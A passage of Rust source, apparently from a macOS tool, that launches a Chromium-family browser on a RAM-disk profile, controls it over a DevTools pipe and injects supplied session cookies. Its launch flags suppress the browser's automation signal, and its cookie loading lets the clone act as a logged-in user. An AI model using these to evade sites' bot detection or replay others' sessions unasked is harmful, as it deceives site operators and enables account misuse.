use crate::browser_clone_guard::{EgressProxy, GuardState};
use crate::{adapters, browser_clone_guard, diagnostics};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::{
    collections::{HashMap, HashSet},
    fmt,
    fs::{self, File},
    io::{self, BufRead, BufReader, Read, Write},
    os::unix::{
        fs::{MetadataExt, PermissionsExt},
        io::{AsRawFd, FromRawFd, OwnedFd},
        process::CommandExt,
    },
    path::{Path, PathBuf},
    process::{Child, Command, Stdio},
    sync::{
        atomic::{AtomicBool, AtomicU64, Ordering},
        mpsc, Arc, Mutex, MutexGuard,
    },
    thread,
    time::{Duration, Instant},
};
use thiserror::Error;
use uuid::Uuid;

const PIPE_FLAG: &str = "--remote-debugging-pipe";
const FRAME_LIMIT_BYTES: usize = 32 * 1024 * 1024;
const MOUNTS_DIR_NAME: &str = "bridge-clones";
const PROFILE_DIR_NAME: &str = "profile";
const VOLUME_LABEL: &str = "BridgeClone";
const DEFAULT_RAM_DISK_MIB: u64 = 256;
const DEFAULT_READY_TIMEOUT: Duration = Duration::from_secs(20);
const DEFAULT_CALL_TIMEOUT: Duration = Duration::from_secs(10);
const DISK_CACHE_BYTES: u64 = 64 * 1024 * 1024;
const KILL_WAIT: Duration = Duration::from_secs(2);
const FD_SCRUB_CEILING: libc::c_int = 65_536;

const HDIUTIL: &str = "/usr/bin/hdiutil";
const DISKUTIL: &str = "/usr/sbin/diskutil";
const NEWFS_HFS: &str = "/sbin/newfs_hfs";
const PS: &str = "/bin/ps";

#[derive(Debug, Error)]
pub enum CloneError {
    #[error("no supported browser found (looked for Chrome, Brave, Chrome for Testing, Chromium)")]
    NoBrowser,
    #[error("RAM disk: {0}")]
    Volume(String),
    #[error("could not launch the browser: {0}")]
    Launch(String),
    #[error("the browser did not answer within {waited_ms} ms")]
    NotReady { waited_ms: u64 },
    #[error("the browser exited")]
    BrowserExited,
    #[error("browser call {method} timed out")]
    Timeout { method: String },
    #[error("browser call {method} failed: {message}")]
    Cdp { method: String, message: String },
    #[error("no such clone: {0}")]
    UnknownClone(String),
    #[error("invalid cookie: {0}")]
    InvalidCookie(String),
    #[error("the browser did not store cookie {name}")]
    CookieRejected { name: String },
    #[error("cookie {name} was stored as a persistent cookie, not a session cookie")]
    CookieNotSession { name: String },
    #[error("could not stop browser process group {pid}")]
    KillFailed { pid: u32 },
    #[error("clone ledger: {0}")]
    Ledger(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum SameSite {
    Strict,
    Lax,
    None,
}

impl SameSite {
    fn as_cdp(self) -> &'static str {
        match self {
            Self::Strict => "Strict",
            Self::Lax => "Lax",
            Self::None => "None",
        }
    }
}

#[derive(Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CookieSpec {
    pub name: String,
    pub value: String,
    pub domain: String,
    pub path: String,
    pub secure: bool,
    pub http_only: bool,
    pub same_site: Option<SameSite>,
}

impl fmt::Debug for CookieSpec {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("CookieSpec")
            .field("name", &self.name)
            .field("value", &"<redacted>")
            .field("domain", &self.domain)
            .field("path", &self.path)
            .field("secure", &self.secure)
            .field("http_only", &self.http_only)
            .field("same_site", &self.same_site)
            .finish()
    }
}

impl CookieSpec {
    fn path(&self) -> &str {
        if self.path.is_empty() {
            "/"
        } else {
            &self.path
        }
    }

    fn validate(&self) -> Result<(), CloneError> {
        let invalid = |why: &str| {
            Err(CloneError::InvalidCookie(format!(
                "{:?}: {why}",
                self.name
            )))
        };
        if self.name.is_empty() {
            return invalid("the name is empty");
        }
        if self
            .name
            .chars()
            .any(|c| c.is_control() || c.is_whitespace() || c == '=' || c == ';')
        {
            return invalid("the name has forbidden characters");
        }
        if self.value.chars().any(char::is_control) {
            return invalid("the value has control characters");
        }
        if self.domain.is_empty() || self.domain.chars().any(|c| c.is_control() || c == '/') {
            return invalid("the domain is empty or malformed");
        }
        if !self.path().starts_with('/') {
            return invalid("the path must start with /");
        }
        if self.same_site == Some(SameSite::None) && !self.secure {
            return invalid("SameSite=None requires Secure");
        }
        Ok(())
    }

    fn to_cdp(&self) -> Value {
        let mut param = json!({
            "name": self.name,
            "value": self.value,
            "domain": self.domain,
            "path": self.path(),
            "secure": self.secure,
            "httpOnly": self.http_only,
        });
        if let Some(same_site) = self.same_site {
            param["sameSite"] = json!(same_site.as_cdp());
        }
        param
    }
}

#[derive(Debug, Clone)]
pub struct CloneConfig {
    pub browser: Option<PathBuf>,
    pub search_paths: Option<Vec<PathBuf>>,
    pub ready_timeout: Duration,
    pub call_timeout: Duration,
    pub ram_disk_mib: u64,
    pub headless: bool,
    pub guarded: bool,
}

impl Default for CloneConfig {
    fn default() -> Self {
        Self {
            browser: None,
            search_paths: None,
            ready_timeout: DEFAULT_READY_TIMEOUT,
            call_timeout: DEFAULT_CALL_TIMEOUT,
            ram_disk_mib: DEFAULT_RAM_DISK_MIB,
            headless: false,
            guarded: false,
        }
    }
}

impl CloneConfig {
    pub fn from_env() -> Self {
        Self {
            browser: std::env::var_os("BRIDGE_CLONE_BROWSER")
                .filter(|value| !value.is_empty())
                .map(PathBuf::from),
            ..Self::default()
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CloneInfo {
    pub id: String,
    pub pid: u32,
    pub mount: PathBuf,
    pub product: String,
}

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct SweepReport {
    pub killed: Vec<u32>,
    pub ejected: Vec<PathBuf>,
    pub rejected: Vec<PathBuf>,
    pub failed: Vec<(PathBuf, String)>,
}

impl SweepReport {
    pub fn is_empty(&self) -> bool {
        self.killed.is_empty()
            && self.ejected.is_empty()
            && self.rejected.is_empty()
            && self.failed.is_empty()
    }
}

pub fn discover_browser() -> Option<PathBuf> {
    default_browser_candidates()
        .into_iter()
        .find(|candidate| candidate.is_file())
}

fn default_browser_candidates() -> Vec<PathBuf> {
    const APPS: [&str; 4] = [
        "Google Chrome",
        "Brave Browser",
        "Google Chrome for Testing",
        "Chromium",
    ];
    let mut roots = vec![PathBuf::from("/Applications")];
    if let Some(home) = std::env::var_os("HOME") {
        roots.push(PathBuf::from(home).join("Applications"));
    }
    let mut candidates = Vec::new();
    for app in APPS {
        for root in &roots {
            candidates.push(
                root.join(format!("{app}.app"))
                    .join("Contents/MacOS")
                    .join(app),
            );
        }
    }
    candidates
}

fn lock<T>(mutex: &Mutex<T>) -> MutexGuard<'_, T> {
    mutex.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
}

fn launch_args(profile: &Path, headless: bool) -> Vec<String> {
    let mut args = vec![
        format!("--user-data-dir={}", profile.display()),
        PIPE_FLAG.to_owned(),
        "--disable-blink-features=AutomationControlled".to_owned(),
        "--no-first-run".to_owned(),
        "--no-default-browser-check".to_owned(),
        "--use-mock-keychain".to_owned(),
        "--password-store=basic".to_owned(),
        "--disable-sync".to_owned(),
        "--disable-background-networking".to_owned(),
        "--disable-component-update".to_owned(),
        "--disable-breakpad".to_owned(),
        format!("--disk-cache-size={DISK_CACHE_BYTES}"),
        "--enable-unsafe-extension-debugging".to_owned(),
    ];
    if headless {
        args.push("--headless=new".to_owned());
    }
    args.push("about:blank".to_owned());
    args
}

fn validate_launch_args(args: &[String]) -> Result<(), CloneError> {
    if args.iter().any(|arg| {
        matches!(arg.split('=').next(), Some("--enable-automation" | "--test-type"))
    }) {
        return Err(CloneError::Launch(
            "refusing browser automation switches".into(),
        ));
    }
    if args.iter().any(|arg| {
        arg.starts_with("--remote-debugging-port") || arg.starts_with("--remote-debugging-address")
    }) {
        return Err(CloneError::Launch(
            "refusing to expose a TCP debugging port".into(),
        ));
    }
    if !args.iter().any(|arg| arg == PIPE_FLAG) {
        return Err(CloneError::Launch(
            "the debugging pipe flag is missing".into(),
        ));
    }
    if !args.iter().any(|arg| arg.starts_with("--user-data-dir=")) {
        return Err(CloneError::Launch("no temporary profile was given".into()));
    }
    Ok(())
}

pub(crate) type EventHandler = Arc<dyn Fn(&Value) + Send + Sync>;

pub(crate) struct CdpPipe {
    writer: Mutex<File>,
    pending: Arc<Mutex<HashMap<u64, mpsc::Sender<Value>>>>,
    on_event: Arc<Mutex<Option<EventHandler>>>,
    next_id: AtomicU64,
    closed: Arc<AtomicBool>,
}

impl CdpPipe {
    fn start(from_browser: File, to_browser: File) -> Arc<Self> {
        let pending: Arc<Mutex<HashMap<u64, mpsc::Sender<Value>>>> = Arc::default();
        let on_event: Arc<Mutex<Option<EventHandler>>> = Arc::default();
        let closed = Arc::new(AtomicBool::new(false));
        {
            let pending = Arc::clone(&pending);
            let on_event = Arc::clone(&on_event);
            let closed = Arc::clone(&closed);
            thread::spawn(move || {
                let mut reader = BufReader::new(from_browser);
                while let Ok(Some(frame)) = read_frame(&mut reader, FRAME_LIMIT_BYTES) {
                    let Ok(message) = serde_json::from_slice::<Value>(&frame) else {
                        continue;
                    };
                    let Some(id) = message.get("id").and_then(Value::as_u64) else {
                        if message.get("method").is_some() {
                            let handler = lock(&on_event).clone();
                            if let Some(handler) = handler {
                                handler(&message);
                            }
                        }
                        continue;
                    };
                    let waiter = lock(&pending).remove(&id);
                    if let Some(waiter) = waiter {
                        let _ = waiter.send(message);
                    }
                }
                closed.store(true, Ordering::SeqCst);
                lock(&pending).clear();
            });
        }
        Arc::new(Self {
            writer: Mutex::new(to_browser),
            pending,
            on_event,
            next_id: AtomicU64::new(1),
            closed,
        })
    }

    pub(crate) fn call(&self, method: &str, params: Value, timeout: Duration) -> Result<Value, CloneError> {
        self.request(None, method, params, timeout)
    }

    pub(crate) fn request(
        &self,
        session_id: Option<&str>,
        method: &str,
        params: Value,
        timeout: Duration,
    ) -> Result<Value, CloneError> {
        let id = self.next_id.fetch_add(1, Ordering::SeqCst);
        let (reply_tx, reply_rx) = mpsc::channel();
        lock(&self.pending).insert(id, reply_tx);
        if self.closed.load(Ordering::SeqCst) {
            lock(&self.pending).remove(&id);
            return Err(CloneError::BrowserExited);
        }
        let mut message = json!({ "id": id, "method": method, "params": params });
        if let Some(session_id) = session_id {
            message["sessionId"] = json!(session_id);
        }
        let mut frame = serde_json::to_vec(&message).map_err(|error| CloneError::Cdp {
            method: method.to_owned(),
            message: error.to_string(),
        })?;
        frame.push(0);
        let written = lock(&self.writer).write_all(&frame);
        if written.is_err() {
            lock(&self.pending).remove(&id);
            return Err(CloneError::BrowserExited);
        }
        match reply_rx.recv_timeout(timeout) {
            Ok(reply) => match reply.get("error") {
                Some(error) => Err(CloneError::Cdp {
                    method: method.to_owned(),
                    message: error
                        .get("message")
                        .and_then(Value::as_str)
                        .unwrap_or("unknown error")
                        .to_owned(),
                }),
                None => Ok(reply.get("result").cloned().unwrap_or(Value::Null)),
            },
            Err(mpsc::RecvTimeoutError::Timeout) => {
                lock(&self.pending).remove(&id);
                Err(CloneError::Timeout {
                    method: method.to_owned(),
                })
            }
            Err(mpsc::RecvTimeoutError::Disconnected) => Err(CloneError::BrowserExited),
        }
    }

    fn send_no_wait(&self, session_id: Option<&str>, method: &str, params: Value) {
        let id = self.next_id.fetch_add(1, Ordering::SeqCst);
        let mut message = json!({ "id": id, "method": method, "params": params });
        if let Some(session_id) = session_id {
            message["sessionId"] = json!(session_id);
        }
        if let Ok(mut frame) = serde_json::to_vec(&message) {
            frame.push(0);
            let _ = lock(&self.writer).write_all(&frame);
        }
    }

    pub(crate) fn set_event_handler(&self, handler: EventHandler) {
        *lock(&self.on_event) = Some(handler);
    }

    #[cfg(test)]
    fn is_closed(&self) -> bool {
        self.closed.load(Ordering::SeqCst)
    }
}

fn read_frame<R: BufRead>(reader: &mut R, limit: usize) -> io::Result<Option<Vec<u8>>> {
    let mut frame = Vec::new();
    let read = reader
        .by_ref()
        .take(limit as u64 + 1)
        .read_until(0, &mut frame)?;
    if read == 0 {
        return Ok(None);
    }
    if frame.last() == Some(&0) {
        frame.pop();
        return Ok(Some(frame));
    }
    if frame.len() > limit {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            "browser frame exceeds the size limit",
        ));
    }
    Ok(None)
}

fn os_pipe() -> io::Result<(File, File)> {
    let mut fds = [0 as libc::c_int; 2];
    if unsafe { libc::pipe(fds.as_mut_ptr()) } != 0 {
        return Err(io::Error::last_os_error());
    }
    let (read, write) = unsafe { (OwnedFd::from_raw_fd(fds[0]), OwnedFd::from_raw_fd(fds[1])) };
    Ok((File::from(lift_fd(&read)?), File::from(lift_fd(&write)?)))
}

fn lift_fd(fd: &OwnedFd) -> io::Result<OwnedFd> {
    let moved = unsafe { libc::fcntl(fd.as_raw_fd(), libc::F_DUPFD_CLOEXEC, 10) };
    if moved < 0 {
        return Err(io::Error::last_os_error());
    }
    Ok(unsafe { OwnedFd::from_raw_fd(moved) })
}

pub(crate) fn launch(binary: &Path, args: &[String]) -> Result<(Child, Arc<CdpPipe>), CloneError> {
    validate_launch_args(args)?;
    let launch_error = |error: io::Error| CloneError::Launch(error.to_string());
    let (browser_reads, we_write) = os_pipe().map_err(launch_error)?;
    let (we_read, browser_writes) = os_pipe().map_err(launch_error)?;
    let (read_fd, write_fd) = (browser_reads.as_raw_fd(), browser_writes.as_raw_fd());

    let mut command = Command::new(binary);
    command
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    adapters::configure_process_group(&mut command);
    let fd_limit = match unsafe { libc::sysconf(libc::_SC_OPEN_MAX) } {
        limit if limit > 0 && limit < FD_SCRUB_CEILING as libc::c_long => limit as libc::c_int,
        _ => FD_SCRUB_CEILING,
    };
    unsafe {
        command.pre_exec(move || {
            if libc::dup2(read_fd, 3) < 0 || libc::dup2(write_fd, 4) < 0 {
                return Err(io::Error::last_os_error());
            }
            for fd in 5..fd_limit {
                libc::fcntl(fd, libc::F_SETFD, libc::FD_CLOEXEC);
            }
            Ok(())
        });
    }
    let child = command
        .spawn()
        .map_err(|error| CloneError::Launch(format!("{}: {error}", binary.display())))?;
    drop(browser_reads);
    drop(browser_writes);
    Ok((child, CdpPipe::start(we_read, we_write)))
}

fn load_session_over(
    pipe: &CdpPipe,
    cookies: &[CookieSpec],
    timeout: Duration,
) -> Result<(), CloneError> {
    if cookies.is_empty() {
        return Ok(());
    }
    for cookie in cookies {
        cookie.validate()?;
    }
    let params = json!({ "cookies": cookies.iter().map(CookieSpec::to_cdp).collect::<Vec<_>>() });
    pipe.call("Storage.setCookies", params, timeout)?;

    let readback = pipe.call("Storage.getCookies", json!({}), timeout)?;
    let stored: &[Value] = readback
        .get("cookies")
        .and_then(Value::as_array)
        .map(Vec::as_slice)
        .unwrap_or(&[]);
    for cookie in cookies {
        let wanted_domain = cookie.domain.trim_start_matches('.');
        let found = stored.iter().find(|entry| {
            entry.get("name").and_then(Value::as_str) == Some(cookie.name.as_str())
                && entry.get("path").and_then(Value::as_str) == Some(cookie.path())
                && entry
                    .get("domain")
                    .and_then(Value::as_str)
                    .is_some_and(|domain| {
                        domain.trim_start_matches('.').eq_ignore_ascii_case(wanted_domain)
                    })
        });
        match found {
            None => {
                return Err(CloneError::CookieRejected {
                    name: cookie.name.clone(),
                })
            }
            Some(entry) if entry.get("session").and_then(Value::as_bool) != Some(true) => {
                return Err(CloneError::CookieNotSession {
                    name: cookie.name.clone(),
                })
            }
            Some(_) => {}
        }
    }
    Ok(())
}

trait VolumeBackend: Send + Sync {
    fn create(&self, mount: &Path, size_mib: u64) -> Result<(), CloneError>;
    fn eject(&self, mount: &Path) -> Result<(), CloneError>;
}

struct RamDisk;

impl VolumeBackend for RamDisk {
    fn create(&self, mount: &Path, size_mib: u64) -> Result<(), CloneError> {
        let sectors = size_mib.saturating_mul(2048);
        let attached = run_tool(HDIUTIL, &["attach", "-nomount", &format!("ram://{sectors}")])?;
        let device = attached
            .split_whitespace()
            .next()
            .filter(|device| device.starts_with("/dev/disk"))
            .map(str::to_owned)
            .ok_or_else(|| CloneError::Volume("hdiutil did not name a device".into()))?;
        let build = || -> Result<(), CloneError> {
            run_tool(NEWFS_HFS, &["-v", VOLUME_LABEL, &device])?;
            create_private_dir(mount)?;
            run_tool(
                DISKUTIL,
                &[
                    "mount",
                    "-mountOptions",
                    "nobrowse,nosuid,nodev",
                    "-mountPoint",
                    &mount.to_string_lossy(),
                    &device,
                ],
            )?;
            fs::set_permissions(mount, fs::Permissions::from_mode(0o700))
                .map_err(|error| CloneError::Volume(format!("{}: {error}", mount.display())))?;
            let _ = fs::write(mount.join(".metadata_never_index"), b"");
            Ok(())
        };
        if let Err(error) = build() {
            let _ = run_tool(HDIUTIL, &["detach", &device, "-force"]);
            let _ = fs::remove_dir(mount);
            return Err(error);
        }
        Ok(())
    }

    fn eject(&self, mount: &Path) -> Result<(), CloneError> {
        if is_mount_point(mount) {
            let target = mount.to_string_lossy();
            if run_tool(HDIUTIL, &["detach", &target, "-force"]).is_err() {
                run_tool(DISKUTIL, &["eject", &target])?;
            }
            if is_mount_point(mount) {
                return Err(CloneError::Volume(format!(
                    "{} is still mounted after eject",
                    mount.display()
                )));
            }
        }
        remove_leftover(mount)
    }
}

fn run_tool(tool: &str, args: &[&str]) -> Result<String, CloneError> {
    let output = Command::new(tool)
        .args(args)
        .stdin(Stdio::null())
        .output()
        .map_err(|error| CloneError::Volume(format!("{tool}: {error}")))?;
    if !output.status.success() {
        let name = Path::new(tool)
            .file_name()
            .and_then(|name| name.to_str())
            .unwrap_or(tool);
        return Err(CloneError::Volume(format!(
            "{name} {} failed: {}",
            args.first().copied().unwrap_or(""),
            String::from_utf8_lossy(&output.stderr).trim()
        )));
    }
    Ok(String::from_utf8_lossy(&output.stdout).into_owned())
}

fn create_private_dir(path: &Path) -> Result<(), CloneError> {
    fs::create_dir_all(path)
        .and_then(|()| fs::set_permissions(path, fs::Permissions::from_mode(0o700)))
        .map_err(|error| CloneError::Volume(format!("{}: {error}", path.display())))
}

fn is_mount_point(path: &Path) -> bool {
    let Ok(meta) = fs::symlink_metadata(path) else {
        return false;
    };
    if !meta.is_dir() {
        return false;
    }
    let Some(parent) = path.parent() else {
        return true;
    };
    fs::symlink_metadata(parent).is_ok_and(|parent_meta| parent_meta.dev() != meta.dev())
}

fn remove_leftover(path: &Path) -> Result<(), CloneError> {
    let removed = match fs::symlink_metadata(path) {
        Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(()),
        Err(error) => Err(error),
        Ok(meta) if meta.is_dir() => fs::remove_dir_all(path),
        Ok(_) => fs::remove_file(path),
    };
    removed.map_err(|error| CloneError::Volume(format!("{}: {error}", path.display())))
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
struct LedgerRecord {
    pid: Option<u32>,
    mount: PathBuf,
}

struct Ledger {
    path: PathBuf,
    write_lock: Mutex<()>,
}

impl Ledger {
    fn new(path: PathBuf) -> Self {
        Self {
            path,
            write_lock: Mutex::new(()),
        }
    }

    fn load(&self) -> Vec<LedgerRecord> {
        let bytes = match fs::read(&self.path) {
            Ok(bytes) => bytes,
            Err(error) if error.kind() == io::ErrorKind::NotFound => return Vec::new(),
            Err(error) => {
                diagnostics::record(&format!("bridge: browser clone ledger unreadable: {error}"));
                return Vec::new();
            }
        };
        serde_json::from_slice(&bytes).unwrap_or_else(|error| {
            diagnostics::record(&format!("bridge: browser clone ledger corrupt: {error}"));
            Vec::new()
        })
    }

    fn upsert(&self, record: LedgerRecord) -> Result<(), CloneError> {
        let _held = lock(&self.write_lock);
        let mut records = self.load();
        if let Some(index) = records.iter().position(|r| r.mount == record.mount) {
            records[index] = record;
        } else {
            records.push(record);
        }
        self.write(&records)
    }

    fn remove(&self, mount: &Path) -> Result<(), CloneError> {
        let _held = lock(&self.write_lock);
        let mut records = self.load();
        records.retain(|record| record.mount != mount);
        self.write(&records)
    }

    fn write(&self, records: &[LedgerRecord]) -> Result<(), CloneError> {
        if records.is_empty() {
            return match fs::remove_file(&self.path) {
                Ok(()) => Ok(()),
                Err(error) if error.kind() == io::ErrorKind::NotFound => Ok(()),
                Err(error) => Err(ledger_error(error)),
            };
        }
        if let Some(parent) = self.path.parent() {
            fs::create_dir_all(parent).map_err(ledger_error)?;
        }
        let bytes = serde_json::to_vec_pretty(records).map_err(ledger_error)?;
        let pending = self.path.with_extension("json.tmp");
        fs::write(&pending, bytes).map_err(ledger_error)?;
        fs::set_permissions(&pending, fs::Permissions::from_mode(0o600)).map_err(ledger_error)?;
        fs::rename(&pending, &self.path).map_err(ledger_error)
    }
}

fn ledger_error(error: impl fmt::Display) -> CloneError {
    CloneError::Ledger(error.to_string())
}

struct LiveClone {
    child: Child,
    pipe: Arc<CdpPipe>,
    mount: PathBuf,
    guard: Option<Arc<Mutex<GuardState>>>,
    _proxy: Option<Arc<EgressProxy>>,
    page_session: Mutex<Option<String>>,
}

pub struct CloneSupervisor {
    ledger: Ledger,
    mounts_dir: PathBuf,
    backend: Box<dyn VolumeBackend>,
    config: CloneConfig,
    clones: Mutex<HashMap<String, LiveClone>>,
}

impl CloneSupervisor {
    pub fn new(ledger_path: PathBuf) -> Arc<Self> {
        Self::with_parts(
            ledger_path,
            std::env::temp_dir().join(MOUNTS_DIR_NAME),
            Box::new(RamDisk),
            CloneConfig::from_env(),
        )
    }

    pub fn guarded(ledger_path: PathBuf) -> Arc<Self> {
        Self::with_parts(
            ledger_path,
            std::env::temp_dir().join(MOUNTS_DIR_NAME),
            Box::new(RamDisk),
            CloneConfig {
                guarded: true,
                ..CloneConfig::from_env()
            },
        )
    }

    #[doc(hidden)]
    pub fn with_ram_disk(
        ledger_path: PathBuf,
        mounts_dir: PathBuf,
        config: CloneConfig,
    ) -> Arc<Self> {
        Self::with_parts(ledger_path, mounts_dir, Box::new(RamDisk), config)
    }

    fn with_parts(
        ledger_path: PathBuf,
        mounts_dir: PathBuf,
        backend: Box<dyn VolumeBackend>,
        config: CloneConfig,
    ) -> Arc<Self> {
        Arc::new(Self {
            ledger: Ledger::new(ledger_path),
            mounts_dir,
            backend,
            config,
            clones: Mutex::new(HashMap::new()),
        })
    }

    pub fn spawn_clone(&self) -> Result<CloneInfo, CloneError> {
        let binary = self.resolve_browser()?;
        let mut id = Uuid::new_v4().simple().to_string();
        id.truncate(12);
        let mount = self.mounts_dir.join(&id);

        create_private_dir(&self.mounts_dir)?;
        self.ledger.upsert(LedgerRecord {
            pid: None,
            mount: mount.clone(),
        })?;
        if let Err(error) = self.backend.create(&mount, self.config.ram_disk_mib) {
            self.discard(&mount);
            return Err(error);
        }

        let (guard, proxy) = if self.config.guarded {
            let state = Arc::new(Mutex::new(GuardState::new()));
            match EgressProxy::start(Arc::clone(&state)) {
                Ok(proxy) => (Some(state), Some(proxy)),
                Err(error) => {
                    self.discard(&mount);
                    return Err(CloneError::Launch(format!("egress proxy: {error}")));
                }
            }
        } else {
            (None, None)
        };

        let profile = mount.join(PROFILE_DIR_NAME);
        let mut args = launch_args(&profile, self.config.headless);
        if let Some(proxy) = &proxy {
            args.extend(proxy.launch_args());
        }
        let launched = fs::create_dir(&profile)
            .map_err(|error| CloneError::Launch(format!("profile dir: {error}")))
            .and_then(|()| launch(&binary, &args));
        let (child, pipe) = match launched {
            Ok(launched) => launched,
            Err(error) => {
                self.discard(&mount);
                return Err(error);
            }
        };

        let pid = child.id();
        let live = LiveClone {
            child,
            pipe: Arc::clone(&pipe),
            mount: mount.clone(),
            guard: guard.clone(),
            _proxy: proxy,
            page_session: Mutex::new(None),
        };
        if let Err(error) = self.ledger.upsert(LedgerRecord {
            pid: Some(pid),
            mount: mount.clone(),
        }) {
            let _ = self.teardown(live);
            return Err(error);
        }
        match self.await_ready(&pipe) {
            Ok(product) => {
                if let Some(state) = &guard {
                    let weak = Arc::downgrade(&pipe);
                    let state = Arc::clone(state);
                    pipe.set_event_handler(Arc::new(move |event| {
                        if event.get("method").and_then(Value::as_str)
                            != Some("Fetch.requestPaused")
                        {
                            return;
                        }
                        let Some(pipe) = weak.upgrade() else { return };
                        let params = event.get("params").cloned().unwrap_or(Value::Null);
                        let (command, command_params, _record) =
                            browser_clone_guard::fetch_verdict(&state, &params);
                        pipe.send_no_wait(None, command, command_params);
                    }));
                    let (method, params) = browser_clone_guard::fetch_enable_command();
                    if let Err(error) = pipe.call(method, params, self.config.call_timeout) {
                        let _ = self.teardown(live);
                        return Err(error);
                    }
                }
                lock(&self.clones).insert(id.clone(), live);
                Ok(CloneInfo {
                    id,
                    pid,
                    mount,
                    product,
                })
            }
            Err(error) => {
                let _ = self.teardown(live);
                Err(error)
            }
        }
    }

    pub fn clone_guard(&self, clone_id: &str) -> Option<Arc<Mutex<GuardState>>> {
        lock(&self.clones).get(clone_id).and_then(|clone| clone.guard.clone())
    }

    pub(crate) fn tool_call(
        &self,
        clone_id: &str,
        method: &str,
        params: Value,
    ) -> Result<Value, CloneError> {
        self.pipe(clone_id)?.call(method, params, self.config.call_timeout)
    }

    pub(crate) fn page_call(
        &self,
        clone_id: &str,
        method: &str,
        params: Value,
    ) -> Result<Value, CloneError> {
        let session = self.ensure_page_session(clone_id)?;
        self.pipe(clone_id)?
            .request(Some(&session), method, params, self.config.call_timeout)
    }

    fn ensure_page_session(&self, clone_id: &str) -> Result<String, CloneError> {
        if let Some(existing) = self
            .clones
            .lock()
            .unwrap_or_else(|p| p.into_inner())
            .get(clone_id)
            .and_then(|clone| clone.page_session.lock().unwrap_or_else(|p| p.into_inner()).clone())
        {
            return Ok(existing);
        }
        let pipe = self.pipe(clone_id)?;
        let target = pipe.call(
            "Target.createTarget",
            json!({ "url": "about:blank" }),
            self.config.call_timeout,
        )?;
        let target_id = target
            .get("targetId")
            .and_then(Value::as_str)
            .ok_or_else(|| CloneError::Cdp {
                method: "Target.createTarget".into(),
                message: "no targetId".into(),
            })?;
        let attached = pipe.call(
            "Target.attachToTarget",
            json!({ "targetId": target_id, "flatten": true }),
            self.config.call_timeout,
        )?;
        let session = attached
            .get("sessionId")
            .and_then(Value::as_str)
            .ok_or_else(|| CloneError::Cdp {
                method: "Target.attachToTarget".into(),
                message: "no sessionId".into(),
            })?
            .to_owned();
        let _ = pipe.request(Some(&session), "Page.enable", json!({}), self.config.call_timeout);
        if let Some(clone) = self
            .clones
            .lock()
            .unwrap_or_else(|p| p.into_inner())
            .get(clone_id)
        {
            *clone.page_session.lock().unwrap_or_else(|p| p.into_inner()) = Some(session.clone());
        }
        Ok(session)
    }

    pub fn load_session(&self, clone_id: &str, cookies: Vec<CookieSpec>) -> Result<(), CloneError> {
        let pipe = self.pipe(clone_id)?;
        load_session_over(&pipe, &cookies, self.config.call_timeout)
    }

    pub fn destroy(&self, clone_id: &str) -> Result<(), CloneError> {
        let clone = lock(&self.clones)
            .remove(clone_id)
            .ok_or_else(|| CloneError::UnknownClone(clone_id.to_owned()))?;
        self.teardown(clone)
    }

    pub fn sweep_orphans(&self) -> SweepReport {
        let mut report = SweepReport::default();
        let records = self.ledger.load();
        if records.is_empty() {
            return report;
        }
        let ours: HashSet<PathBuf> = lock(&self.clones)
            .values()
            .map(|clone| clone.mount.clone())
            .collect();
        for record in records {
            if ours.contains(&record.mount) {
                continue;
            }
            if !self.owns_mount(&record.mount) {
                let _ = self.ledger.remove(&record.mount);
                report.rejected.push(record.mount);
                continue;
            }
            if let Some(pid) = record.pid {
                if process_group_mentions(pid, &record.mount.to_string_lossy()) {
                    if kill_group_now(pid) {
                        report.killed.push(pid);
                    } else {
                        report
                            .failed
                            .push((record.mount, format!("could not stop process group {pid}")));
                        continue;
                    }
                }
            }
            match self.backend.eject(&record.mount) {
                Ok(()) => {
                    let _ = self.ledger.remove(&record.mount);
                    report.ejected.push(record.mount);
                }
                Err(error) => report.failed.push((record.mount, error.to_string())),
            }
        }
        if !report.is_empty() {
            diagnostics::record(&format!(
                "bridge: browser clone sweep killed={} ejected={} rejected={} failed={}",
                report.killed.len(),
                report.ejected.len(),
                report.rejected.len(),
                report.failed.len()
            ));
        }
        report
    }

    fn resolve_browser(&self) -> Result<PathBuf, CloneError> {
        if let Some(explicit) = &self.config.browser {
            return if explicit.is_file() {
                Ok(explicit.clone())
            } else {
                Err(CloneError::NoBrowser)
            };
        }
        self.config
            .search_paths
            .clone()
            .unwrap_or_else(default_browser_candidates)
            .into_iter()
            .find(|candidate| candidate.is_file())
            .ok_or(CloneError::NoBrowser)
    }

    fn await_ready(&self, pipe: &CdpPipe) -> Result<String, CloneError> {
        let started = Instant::now();
        match pipe.call("Browser.getVersion", json!({}), self.config.ready_timeout) {
            Ok(version) => Ok(version
                .get("product")
                .and_then(Value::as_str)
                .unwrap_or("unknown")
                .to_owned()),
            Err(CloneError::Timeout { .. }) => Err(CloneError::NotReady {
                waited_ms: started.elapsed().as_millis() as u64,
            }),
            Err(other) => Err(other),
        }
    }

    fn pipe(&self, clone_id: &str) -> Result<Arc<CdpPipe>, CloneError> {
        lock(&self.clones)
            .get(clone_id)
            .map(|clone| Arc::clone(&clone.pipe))
            .ok_or_else(|| CloneError::UnknownClone(clone_id.to_owned()))
    }

    fn owns_mount(&self, mount: &Path) -> bool {
        mount.parent() == Some(self.mounts_dir.as_path())
            && mount
                .file_name()
                .and_then(|name| name.to_str())
                .is_some_and(|name| {
                    !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric())
                })
    }

    fn discard(&self, mount: &Path) {
        if self.backend.eject(mount).is_ok() {
            let _ = self.ledger.remove(mount);
        }
    }

    fn teardown(&self, mut clone: LiveClone) -> Result<(), CloneError> {
        let pid = clone.child.id();
        let stopped = kill_group_now(pid);
        if stopped {
            let _ = clone.child.wait();
        } else {
            let _ = clone.child.try_wait();
        }
        drop(clone.pipe);
        let ejected = self.backend.eject(&clone.mount);
        if ejected.is_ok() && stopped {
